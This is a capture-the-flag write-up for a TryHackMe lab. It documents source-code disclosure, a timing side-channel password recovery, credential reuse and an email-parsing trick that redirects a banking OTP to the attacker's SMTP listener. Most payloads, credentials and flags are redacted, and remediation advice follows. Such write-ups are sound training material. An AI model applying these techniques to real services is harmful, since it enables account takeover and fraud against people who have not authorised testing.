# BreachBlocker Unlocker Challenge

![BreachBlocker Unlocker Challenge](./../IMAGES/breachblocker_unlocker_img.png?raw=true)

**Category:** *Standalone Challenge* | **Section:** *[TryHackMe Challenges](https://tryhackme.com/challenges)* | **Challenge:** *[BreachBlocker Unlocker](https://tryhackme.com/room/sq4-aoc2025-32LoZ4zePK)*

> [!IMPORTANT]
>
> **Working writeup notice:** This was a working and verified writeup at the time of writing on **29 November 2026**. The lab was started on 28 November 2026 and all three flags were recovered by 29 November 2026.
>
> **Spoiler warning:** This writeup documents the full attack chain. Credentials, account names, database filenames, recovered password values, the exact email bypass payload, OTP codes and flags have been redacted.
>
> **Please note:** The target IP address was dynamically allocated by TryHackMe. The assessment was performed from my own Kali Linux VM, hosted in VMware Workstation and connected to the TryHackMe VPN.
>
> The following placeholders are used throughout:
>
> - `<TARGET_IP>` represents the IP address allocated to the target machine.
> - `<TUN0_IP>` represents the IP address assigned to the Kali Linux `tun0` interface at the relevant stage of the lab.
> - `<REDACTED>` represents credentials, account names, sensitive file contents, exact exploit values or other direct challenge giveaways.
> - `THM{....}` represents a redacted TryHackMe flag.
>
> Replace placeholders with values discovered in your own authorised lab before running commands. Redacted transcripts are extracts of observed results, not additional tests.
>
> **License:** Unless otherwise stated, all writeups and documentation in this repository are licensed under [CC BY 4.0](https://creativecommons.org/licenses/by/4.0/). Any original scripts or code snippets are provided under the [MIT Licence](https://opensource.org/license/mit/).

## About TryHackMe

[TryHackMe](https://tryhackme.com/) provides practical cyber security training through interactive rooms and controlled lab environments. This challenge offers hands-on experience of web application reconnaissance, source code analysis, authentication weaknesses, timing side-channel attacks and email-based two-factor authentication.

Credit goes to the TryHackMe team and the wider cyber security community for creating and supporting these learning environments.

## Lab Summary

BreachBlocker Unlocker is an Advent of Cyber 2025 side quest built around a fictional mobile phone portal. Hopper must recover the final key associated with the stolen charity funds by investigating the applications on Sir BreachBlocker's seized phone.

The successful attack chain involved:

1. Preparing the Kali VM and mapping the target hostname.
2. Discovering the exposed SSH, SMTP and HTTPS services.
3. Inspecting the client-side JavaScript and exposed server-side Python source.
4. Recovering the CODE_FLAG from the Python source.
5. Identifying the Hopflix password validation timing weakness.
6. Determining the password length and recovering the password character by character.
7. Authenticating to Hopflix and recovering the HOPFLIX_FLAG.
8. Confirming credential reuse against the banking application.
9. Preparing an SMTP listener and resolving a changed VPN address.
10. Exploiting inconsistent email address interpretation to receive the banking OTP.
11. Completing server-side 2FA verification and recovering the BANK_FLAG.

Confirmed lab details used during the walkthrough:

```text
Target IP: <TARGET_IP>
Kali tun0 IP: <TUN0_IP>
Attacker working directory: /tmp/VK/
Local hostname: breachblocker.thm
Virtualisation: VMware Workstation
Attacker operating system: Kali Linux
Shell user: root
Application URL: https://breachblocker.thm/
```

### VPN and Local Hostname Preparation

The target was mapped to `breachblocker.thm` in the Kali VM's `/etc/hosts` file. The required entry was:

```text
<TARGET_IP> breachblocker.thm
```

For a fresh setup, edit the file as root:

```bash
nano /etc/hosts
```

Add or update the entry rather than creating duplicate mappings. The following are useful verification commands for a new session:

```bash
getent hosts breachblocker.thm
ip route get <TARGET_IP>
ip -4 addr show dev tun0
```

These are recommended preparation checks; the recorded initial evidence was the successful RustScan/Nmap scan and subsequent HTTPS requests. The `tun0` address was explicitly checked later when the SMTP listener failed to bind.

> [!TIP]
>
> When using your own Kali Linux VM, `/etc/hosts` is particularly important in TryHackMe challenges. Applications can depend on hostname-based routing, virtual hosts, redirects, TLS certificates, cookies or other hostname-specific behaviour.
>
> Over time, the file can become clogged with entries from previous rooms. It is advantageous to keep it clear, tidy and focused on the challenge currently being worked on. Stale or duplicate mappings can point tools at the wrong machine.
>
> Preserve essential system entries such as `localhost` and mappings required by the operating system. Only remove obsolete challenge-specific entries.

Review the file with:

```bash
cat /etc/hosts
```

Once the challenge is finished, use `nano /etc/hosts` to remove the obsolete room mapping if it is no longer needed. Keeping these entries organised is far easier than troubleshooting DNS spaghetti halfway through an assessment.

## Tools Used

| Tool | Purpose |
| --- | --- |
| Kali Linux | Attacker operating system |
| VMware Workstation | Hosting the Kali VM |
| TryHackMe VPN | Connectivity to the authorised lab |
| RustScan | Initial TCP port discovery |
| Nmap | Service identification and default script scanning |
| cURL | HTTPS requests, source retrieval, API interaction and cookie handling |
| grep | Extracting script references from HTML |
| tee | Preserving downloaded source and recovery output |
| Python 3 | Authentication timing measurements and password recovery |
| Python `requests` | Reusable HTTP sessions and JSON requests |
| Python `statistics`, `time`, `random` and `string` | Median calculations, timing, randomised test order and candidate characters |
| `aiosmtpd` | Local SMTP listener for the lab OTP |
| `ss` | Checking whether TCP port 25 was occupied |
| `ip` | Checking the current VPN interface address |

The walkthrough did not require SSH access, database dumping, password wordlists, a general-purpose web content scanner or a reverse shell.

## Initial Enumeration

### Port and Service Discovery

The target was scanned using RustScan, with Nmap handling service detection and default scripts on the discovered ports:

```bash
rustscan -a <TARGET_IP> --ulimit 5000 -- -sC -sV -Pn
```

Relevant output:

```text
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.14
25/tcp   open  smtp     Postfix smtpd
8443/tcp open  ssl/http nginx 1.29.3

http-title: Mobile Portal
```

| Port | Service | Relevance |
| --- | --- | --- |
| 22 | SSH | Identified during enumeration; not used in the attack chain |
| 25 | SMTP | Relevant to the later email delivery mechanism |
| 8443 | HTTPS | Main attack surface, hosting the Mobile Portal |

The HTTPS service presented a self-signed certificate. cURL's `-k` option was used only within this controlled lab to allow requests despite certificate verification failure.

### Web Technology and Client-Side Source Discovery

Rather than launching a large generic directory scan, the first step was to inspect the portal's HTML for JavaScript references:

```bash
curl -ksS https://breachblocker.thm:8443/ | grep -i '<script'
```

Output:

```html
<script src="main.js"></script>
```

The referenced JavaScript was downloaded and retained locally:

```bash
curl -ksS https://breachblocker.thm:8443/main.js | tee main.js
```

Reviewing `main.js` revealed:

- A hardcoded phone passcode, which is not reproduced here.
- A pre-populated Hopflix account email address.
- A function that explicitly recorded credential-check response times.
- API requests associated with Hopflix login, banking login, OTP delivery and OTP verification.
- Client-side state variables controlling the banking interface.

The client-side state variables alone did not establish that the banking backend could be bypassed. Server-side source analysis was needed to understand the real authentication controls.

## Exploits

### Question 1 - CODE_FLAG - Source Code Disclosure

The preferred reference walkthrough pointed towards an exposed Python source file. Rather than repeat its directory enumeration, the specific file was requested directly and the result verified against the running lab:

```bash
curl -ksS https://breachblocker.thm:8443/main.py | tee main.py
```

The response contained the Flask application source, rather than a rendered web page or an error message.

The relevant static-serving logic was:

```python
@app.route('/<path:path>')
def serve_static(path):
    return send_from_directory('.', path)
```

Serving files from the application's own directory exposed backend source code that should not have been publicly accessible. This was source code disclosure, not a demonstrated arbitrary filesystem traversal vulnerability.

The source disclosed the following implementation details:

| Component | Finding |
| --- | --- |
| Backend | Python Flask |
| Data storage | SQLite |
| Hopflix database | `<REDACTED>` |
| Banking database | `<REDACTED>` |
| Hopflix password checking | Repeated SHA-1 hashing of each character with early rejection |
| Banking credential checking | SHA-256 comparison |
| Session management | Flask session cookies |
| OTP protection | AES-GCM encryption with Base64 representation |
| Remaining flags | Environment variables |

The first flag was present in a source code comment:

```python
#CODE_FLAG = THM{....}
```

#### CODE_FLAG - Discovered First

```text
THM{....}
```

The flag was submitted and accepted by TryHackMe. The exposed source also provided the evidence required for the next two objectives.

### Question 2 - HOPFLIX_FLAG - Observable Timing Discrepancy

#### Understanding the Password Validation Logic

The backend retrieved the stored password representation for the supplied email address. It first checked the length, then hashed and compared each password character individually. Each character was hashed 5,000 times using SHA-1. Processing stopped as soon as a mismatch was encountered.

This creates two observable timing differences:

- An incorrect password length can be rejected before the expensive hashing operation begins.
- A candidate with more correct leading characters causes more hashing operations before rejection.

Although the same error message was returned for incorrect passwords, the execution time provided additional information. This is an example of [CWE-208: Observable Timing Discrepancy](https://cwe.mitre.org/data/definitions/208.html) (MITRE, n.d.).

#### Establishing the Authentication Baseline

The recognised Hopflix email address had already been identified in the JavaScript. A deliberately incorrect password was submitted to establish the API's behaviour:

```bash
curl -ksS -X POST 'https://breachblocker.thm:8443/api/check-credentials' \
  -H 'Content-Type: application/json' \
  -d '{"email":"<REDACTED>","password":"X"}' \
  -w '\nResponse time: %{time_total}s\n'
```

Observed output:

```text
{"error":"Incorrect Password","valid":false}

Response time: 0.136369s
```

The supplied source showed that an unknown account would produce a different error. The returned message therefore supported the conclusion that the account was recognised. A single timing measurement was not sufficient to establish a statistical baseline.

#### Determining the Password Length

A Python timing script tested candidate lengths from 1 to 20 characters. It used a persistent `requests.Session()`, randomised the testing order and measured elapsed time using `time.perf_counter()`.

The actual test used nine rounds with five requests per length per round. The median of the round averages was calculated for each length. This reduced the effect of connection setup and isolated network delays.

The key measurement procedure was:

```text
For each round:
    Randomise the candidate lengths.
    For each length:
        Submit an equal-length placeholder password five times.
        Record the average elapsed time.
For each length:
    Calculate the median of the recorded averages.
Identify the candidate with the highest median.
```

Relevant output (the identified length has been redacted):

```text
[*] Measuring password length timings...
[*] Round 1/9 completed
...
[*] Round 9/9 completed

[*] Median response times:
Other tested lengths: approximately 27.1-27.4 ms
Length <REDACTED>: 34.243 ms

[+] Most likely password length: <REDACTED>
```

The approximate 7 ms separation was consistent with the extra processing required for the first character hash. The subsequent successful password recovery confirmed the selected length.

#### Character-by-Character Password Recovery

The next script used the established length, a lowercase candidate character set from the reference walkthrough and a reusable HTTP session. It retained the recovered prefix, tested each possible next character and padded the remaining positions so that every request had the correct total length.

The candidate order was randomised over 15 rounds for each character position. The script ranked candidates using their median response time and stopped if the difference between the two strongest candidates was less than 3 ms. This threshold was a lab-specific confidence check, not a universal timing attack rule.

An important improvement was to check the API's actual `valid` response for every request. At the final position, a successful authentication is more reliable evidence than the timing difference alone.

The script's logic was:

```text
known_prefix = empty string
For each position in the discovered password length:
    Measure candidate passwords with the known prefix and a trial character.
    Maintain a fixed total password length using padding.
    If the API explicitly confirms valid credentials, stop successfully.
    Rank candidate characters by median response time.
    If confidence is insufficient, stop for investigation.
    Otherwise, append the strongest candidate to the known prefix.
```

The recovery output was saved locally to `hopflix-recovery.txt`. The following are selected, redacted observations from the run:

```text
[*] Starting password recovery
[*] Position 1/<REDACTED>
    <REDACTED>: 40.598 ms
    <REDACTED>: 34.217 ms
[+] Recovered prefix: <REDACTED>

...

[+] PASSWORD VERIFIED: <REDACTED>
```

The leading candidate gained approximately 6-7 ms for each additional correctly identified character. The complete password was recovered and the API explicitly verified it. No password wordlist or offline hash cracking was required.

> [!NOTE]
>
> The measurement procedures are documented above rather than publishing a ready-to-run recovery script containing the challenge's recovered length, account or password. The successful approach depends on the lab's observable timing differences; network conditions and different implementations can change the reliability of the results.

#### Establishing an Authenticated Hopflix Session

The password recovery script did not persist its HTTP session to disk. A separate authentication request was therefore used to create a reusable cURL cookie jar:

```bash
curl -ksS -c hopflix.cookies \
  -X POST 'https://breachblocker.thm:8443/api/check-credentials' \
  -H 'Content-Type: application/json' \
  -d '{"email":"<REDACTED>","password":"<REDACTED>"}'
```

Observed output:

```json
{"valid":true}
```

The source showed that the protected content endpoint required an authenticated session. The saved cookie jar was supplied to that endpoint:

```bash
curl -ksS -b hopflix.cookies \
  https://breachblocker.thm:8443/api/get-last-viewed
```

Redacted output:

```json
{"last_viewed":"THM{....}"}
```

#### HOPFLIX_FLAG - Discovered Second

```text
THM{....}
```

The flag was submitted and accepted by TryHackMe. The recovered credentials also provided the starting point for the banking objective.

### Question 3 - BANK_FLAG - Credential Reuse and Email-Based 2FA

#### Banking Authentication Through Credential Reuse

Source analysis established that the banking application checked an account identifier and a SHA-256 hash of the supplied credential. A successful login created a session and returned the trusted email addresses used for 2FA.

The reference walkthrough suggested testing the previously recovered Hopflix credentials against the banking endpoint. This was verified before considering PIN guessing or database extraction:

```bash
curl -ksS -c bank.cookies \
  -X POST 'https://breachblocker.thm:8443/api/bank-login' \
  -H 'Content-Type: application/json' \
  -d '{"account_id":"<REDACTED>","pin":"<REDACTED>"}'
```

Redacted output:

```json
{"requires_2fa":true,"success":true,"trusted_emails":["<REDACTED>","<REDACTED>"]}
```

This confirmed that the same account credentials worked across both applications. However, the banking session was not yet fully authenticated because 2FA remained outstanding.

#### Analysing the OTP Email Validation

The Python source showed that the application checked the submitted email address, extracted a domain using string splitting and compared the supplied address or extracted domain against the session's trusted values. The address was subsequently handed to the SMTP library for delivery.

The weakness arose because application-level string validation and the downstream SMTP address parser did not interpret certain malformed addresses consistently. An address could be considered trusted by the application while being interpreted as a different delivery destination by the mail system.

The preferred walkthrough documented the specific parsing discrepancy. The exact separator and crafted address are intentionally withheld here as challenge giveaways.

#### Preparing the Local SMTP Listener

A second Kali terminal was opened as root. A local SMTP listener was required to receive the lab-generated message:

```bash
aiosmtpd -n -l <TUN0_IP>:25
```

The initial attempt failed:

```text
OSError: could not bind on any address out of [('<TUN0_IP>', 25)]
```

Before changing the listener or installing additional software, the local TCP port was checked:

```bash
ss -ltnp 'sport = :25'
```

Observed output contained only the column headings, with no listening process listed. This established that no existing TCP listener was shown on port 25.

The VPN interface was then checked:

```bash
ip -4 addr show dev tun0
```

Relevant output:

```text
4: tun0: <POINTOPOINT,NOARP,UP,LOWER_UP> mtu 1380 qdisc noqueue state UP group default qlen 1000
    inet <TUN0_IP>/18 scope global tun0
```

The assigned VPN address had changed since the beginning of the lab. Both the previous and current addresses are represented by `<TUN0_IP>` throughout this document.

After replacing the outdated address with the newly confirmed one, the listener was started again:

```bash
aiosmtpd -n -l <TUN0_IP>:25
```

The listener remained running in the foreground without further binding errors. Binding specifically to the VPN address restricted the listener to that local address, rather than listening on every interface.

> [!TIP]
>
> Always recheck `tun0` before starting a listener, especially after reconnecting to the VPN. A reachable target does not prove that an earlier local VPN address is still assigned to your VM.

#### Receiving the Banking OTP

With the listener running in the second terminal, the original terminal was used to submit the specially crafted address to the OTP endpoint. The existing bank cookie was both read and updated because the backend stored the generated OTP state in the session.

The redacted request was:

```bash
curl -ksS -b bank.cookies -c bank.cookies \
  -X POST 'https://breachblocker.thm:8443/api/send-2fa' \
  -H 'Content-Type: application/json' \
  -d '{"otp_email":"<REDACTED>"}'
```

Observed API response:

```json
{"success":true}
```

The separate SMTP terminal received a message from the target. The relevant output is reproduced with identifying values removed:

```text
---------- MESSAGE FOLLOWS ----------
X-Peer: ('<TARGET_IP>', <REDACTED>)
Subject: Your OTP for HopsecBank

Dear you,
The OTP to access your banking app is <REDACTED>.

Thanks for trusting Hopsec Bank!
------------ END MESSAGE ------------
```

The email delivery confirmed the parser discrepancy in the running lab. The OTP was received directly from the mail message; it was not guessed, brute-forced or decrypted.

#### Completing Server-Side 2FA Verification

The received OTP was submitted using the updated banking cookie jar:

```bash
curl -ksS -b bank.cookies -c bank.cookies \
  -X POST 'https://breachblocker.thm:8443/api/verify-2fa' \
  -H 'Content-Type: application/json' \
  -d '{"code":"<REDACTED>"}'
```

Observed output:

```json
{"success":true}
```

The response confirmed that the server accepted the OTP. The same session cookie needed to be preserved for the final operation.

Generating another OTP at this point would have changed the OTP associated with the session. An incorrect verification attempt would also have removed the stored OTP according to the source code.

#### Releasing the Funds and Recovering the Final Flag

The source confirmed that the funds-release endpoint checked both banking authentication and 2FA verification on the server. Once both requirements had been satisfied, the following request was made:

```bash
curl -ksS -b bank.cookies \
  -X POST 'https://breachblocker.thm:8443/api/release-funds'
```

Redacted output:

```json
{"flag":"THM{....}"}
```

#### BANK_FLAG - Discovered Third

```text
THM{....}
```

The final flag was recovered directly from the authorised lab API. All three requested flags had now been obtained. The recorded session confirms acceptance of the first two flags; submission and acceptance of the final flag were not separately recorded.

### Decoding and Data Transformation

No manual decoding or decryption was required during the successful attack chain.

The source code did contain cryptographic and encoding operations, but these should not be confused with actions performed during exploitation:

| Mechanism | Observed purpose | What was done during the lab |
| --- | --- | --- |
| Repeated SHA-1 | Hopflix character hashing | Measured validation time rather than reversing hashes |
| SHA-256 | Banking credential verification | Tested credential reuse rather than cracking the stored hash |
| AES-GCM | Protecting the generated OTP in session state | Received the OTP through SMTP instead of decrypting it |
| Base64 | Representing the AES nonce, authentication tag and ciphertext | Identified in the source; no manual Base64 decoding performed |
| HTTP cookies | Maintaining Flask session state | Stored and reused through cURL cookie jars; no cookie forgery performed |

The timing attack converted response measurements into a ranked set of likely password characters. This was statistical inference, not hash decryption.

## Full Attack Chain Recap

### 1. VPN and Hostname Preparation

Connected the Kali VM to the TryHackMe VPN and configured `breachblocker.thm` in `/etc/hosts`.

### 2. Service Discovery

Used RustScan and Nmap to identify SSH, SMTP and HTTPS, with the Mobile Portal on TCP port 8443.

### 3. Client-Side Source Analysis

Identified and downloaded the JavaScript file, revealing application endpoints, a hardcoded phone passcode and credential-checking behaviour.

### 4. Server-Side Source Disclosure

Retrieved the exposed Flask source file and identified the server-side authentication implementation.

### 5. First Flag - CODE_FLAG

Recovered the flag from a source code comment.

```text
THM{....}
```

### 6. Authentication Timing Baseline

Confirmed that the Hopflix credential-checking endpoint recognised the supplied account and rejected an incorrect password.

### 7. Password Length Discovery

Compared median response times across candidate lengths and identified the length that triggered additional hashing work.

### 8. Character-by-Character Password Recovery

Used repeated, randomised timing measurements to recover the password, confirming the final candidate through the API's successful authentication response.

### 9. Second Flag - HOPFLIX_FLAG

Established a saved Hopflix session and retrieved the protected content flag.

```text
THM{....}
```

### 10. Banking Credential Reuse

Authenticated to the banking application with the recovered Hopflix credentials and identified that email-based 2FA was still required.

### 11. SMTP Listener Troubleshooting

Checked TCP port 25 and verified the `tun0` interface after a binding error. Corrected the outdated VPN address and started the listener successfully.

### 12. Email Parsing Discrepancy

Submitted the redacted malformed email address and received the banking OTP through the local SMTP listener.

### 13. Server-Side 2FA Verification

Submitted the received code and retained the updated authenticated banking session.

### 14. Final Objective - BANK_FLAG

Requested the funds-release endpoint and recovered the final flag.

```text
THM{....}
```

## Key Lessons

- Fingerprint the application before launching generic directory or path enumeration. The homepage and exposed source gave a more focused route through this challenge.
- Review both client-side and server-side code where available. JavaScript reveals the intended application workflow, but backend code establishes the actual security boundary.
- Never assume that identical authentication error messages prevent information leakage. Execution time can reveal differences in backend processing.
- Repeated measurements, persistent connections, randomised test ordering and medians can reduce noise in timing analysis.
- Verify recovered credentials using an explicit successful authentication response rather than relying solely on timing measurements.
- Credential reuse can turn the compromise of a lower-risk application into access to a more sensitive service.
- Two-factor authentication is only as trustworthy as the process that selects and delivers the second factor.
- Validate input consistently across components. Differences between application validation and downstream parsing can create security bypasses.
- Preserve session cookies between dependent API requests, particularly where authentication and OTP state are updated.
- Revalidate the VPN address before binding a listener. The SMTP issue in this lab was caused by a changed `tun0` address, not missing software or a confirmed port conflict.
- Distinguish confirmed vulnerabilities from observations that were not exploited. The hardcoded phone passcode was identified, but disabling Face ID was not necessary for the successful attack chain.

## Remediation Notes

### Source Code and Static File Security

- Serve only explicitly designated public assets from a dedicated static directory.
- Keep backend source code, databases, configuration files and secrets outside the public document root.
- Avoid broad catch-all file-serving routes that expose application files unintentionally.
- Disable Flask debug mode in production and use a properly configured production WSGI deployment.
- Review deployment artefacts for sensitive comments, test credentials and internal file paths.
- Rotate secrets that may have been exposed and review access logs for unexpected source file requests.

### Client-Side Security

- Never embed reusable authentication secrets or device passcodes in JavaScript.
- Enforce sensitive authorisation decisions on the server rather than trusting client-side variables or hidden interface elements.
- Do not expose unnecessary internal authentication details to the browser.
- Test that direct API requests cannot bypass the server's access controls.

### Password Storage and Timing Attack Resistance

- Store passwords as complete salted password hashes using an appropriate password hashing algorithm such as Argon2id, rather than hashing characters independently or using raw SHA-1 or SHA-256.
- Use a vetted password verification implementation rather than a custom early-exit comparison routine.
- Avoid observable differences between unknown-account and incorrect-password processing where practical.
- Apply proportionate rate limiting, monitoring and controls against repeated authentication attempts.
- Test authentication endpoints for observable timing discrepancies under realistic network conditions.
- Treat added random delays as insufficient on their own; repeated sampling can reduce their effectiveness.

### Credential Reuse and Account Security

- Require unique credentials for independent authentication systems.
- Where appropriate, use a centrally managed identity provider instead of independently duplicating password secrets across services.
- Apply stronger authentication controls to sensitive financial or administrative operations.
- Monitor for repeated authentication failures and unusual successful logins across related services.
- Use breached-password screening and secure credential reset processes.

### Email Address Validation and SMTP Security

- Do not authorise arbitrary recipient strings submitted by the client during 2FA delivery.
- Allow the user to select only a server-side identifier for a previously verified destination, then retrieve the actual address from trusted storage.
- Reject ambiguous or malformed addresses and enforce a consistent parsing policy throughout the application and mail infrastructure.
- Avoid using a simple string split as the sole method of determining an authorised recipient domain.
- Restrict outbound SMTP delivery to approved destinations and mail relays where operationally appropriate.
- Log and investigate attempted OTP delivery to unexpected destinations.

### Two-Factor Authentication and Session Security

- Prefer phishing-resistant authentication, such as WebAuthn, for sensitive operations where appropriate.
- Generate OTPs using a cryptographically secure random number generator rather than a general-purpose pseudorandom generator.
- Give OTPs a short expiry, enforce single use and limit verification and resend attempts.
- Bind OTP challenges to the intended account, session and operation.
- Rotate session identifiers or authentication state appropriately following authentication transitions.
- Protect session cookies using appropriate `Secure`, `HttpOnly` and `SameSite` settings and strong signing keys.
- Continue enforcing server-side authentication and authorisation for the final sensitive action; do not rely on the application interface to hide it.

### Operational Hygiene

- Keep `/etc/hosts` tidy and remove stale room-specific entries without disturbing system-required mappings.
- Record the target IP, hostname and VPN address at the start of each lab.
- Recheck the VPN interface after reconnection or a listener binding error.
- Maintain separate working directories for downloaded source, scripts, session cookies and evidence.
- Stop the SMTP listener with `Ctrl+C` once it is no longer required.
- Treat `hopflix.cookies`, `bank.cookies` and the unredacted recovery output as sensitive local evidence; do not upload them to GitHub.
- Remove obsolete lab files and invalidate sessions when they are no longer needed, subject to evidence retention requirements.
- Redact credentials, IP addresses, exact payloads, OTPs and flags before publishing a writeup.

## Disclaimer

This writeup is intended solely for education, training and documentation of an authorised TryHackMe lab.

All tools, commands, payloads and post-exploitation techniques described here were used within a controlled environment provided by TryHackMe. Permission to interact with the target was granted by the platform owner and operator as part of the room.

The tools and methods documented in this walkthrough represent one successful approach. They are not the only possible techniques, and alternative tools or workflows may produce the same result.

Never test, scan, exploit or access a system without clear and explicit authorisation from its owner.

---
[!["Buy Me A Coffee"](https://www.buymeacoffee.com/assets/img/custom_images/orange_img.png)](https://buymeacoffee.com/v4l1k4hn)  

**Powered on ☕ made with ❤️ by [V4L1K4HN](https://tryhackme.com/p/V4L1K4HN)**  
⭐ If this project is useful, consider starring it on GitHub.
